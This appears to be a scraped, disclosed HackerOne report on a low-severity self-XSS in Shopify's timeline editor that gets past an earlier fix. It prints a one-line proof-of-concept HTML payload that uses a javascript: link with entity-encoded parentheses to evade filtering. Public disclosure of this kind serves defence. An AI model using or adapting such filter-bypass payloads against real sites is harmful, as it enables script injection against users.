---
title: "Timeline Editor Self-XSS (Previous Fix #738072 Incomplete)"
type: raw-vuln-report
source: hackerone
program: shopify
platform_id: "755679"
url: https://hackerone.com/reports/755679
severity: low
state: closed
published: 2020-03-16
submitted: 2019-12-11
fetched_at: 2026-11-04
immutable: true
---

# Timeline Editor Self-XSS (Previous Fix #738072 Incomplete)

## Report Details
- **Report ID**: 755679
- **URL**: https://hackerone.com/reports/755679
- **State**: Closed
- **Severity**: low
- **Submitted**: 2019-12-11T03:05:20.060Z
- **Disclosed**: 2020-03-16T08:32:02.979Z

## Reporter
- **Username**: mosuan
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: shopify

## Vulnerability Information
1.Consistent steps
2.poc: `<img src=1111111><img src=1111111><a href="javascript:alert&#40/1/&#41">axxx</a><svg></svg><img src=1>`
3. {F656339}

## Impact

admin

## Attachments
- 2222222.png
